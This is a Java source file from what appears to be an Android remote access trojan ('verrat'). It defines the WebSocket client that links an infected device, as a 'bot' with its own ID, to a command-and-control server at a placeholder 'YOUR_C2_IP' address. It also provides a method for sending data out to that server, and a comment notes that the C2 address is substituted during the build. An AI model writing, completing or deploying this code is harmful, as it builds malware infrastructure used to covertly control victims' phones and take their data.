package com.verrat.client.utils;

import android.util.Log;
import okhttp3.*;
import java.util.concurrent.TimeUnit;

/**
 * Singleton WebSocket client for the RAT service.
 * C2_BASE_URL is changed before build (GitHub Actions substitutes it).
 */
public class SocketClient {
    public  static final String C2_BASE_URL = "http://YOUR_C2_IP:5000";
    private static final String WS_URL      =
        C2_BASE_URL.replace("http","ws").replace("https","wss") + "/ws/bot/";

    private static OkHttpClient    client;
    private static WebSocket       socket;
    private static WebSocketListener listener;

    public static void init(WebSocketListener l) {
        listener = l;
        client   = new OkHttpClient.Builder()
            .readTimeout(0, TimeUnit.SECONDS)
            .pingInterval(20, TimeUnit.SECONDS)
            .build();
    }

    public static void connect(String botId) {
        if (client == null) return;
        socket = client.newWebSocket(
            new Request.Builder().url(WS_URL + botId).build(), listener);
    }

    public static void emitData(String json) {
        if (socket != null) socket.send(json);
    }

    public static void disconnect() {
        if (socket != null) socket.close(1000, null);
    }
}
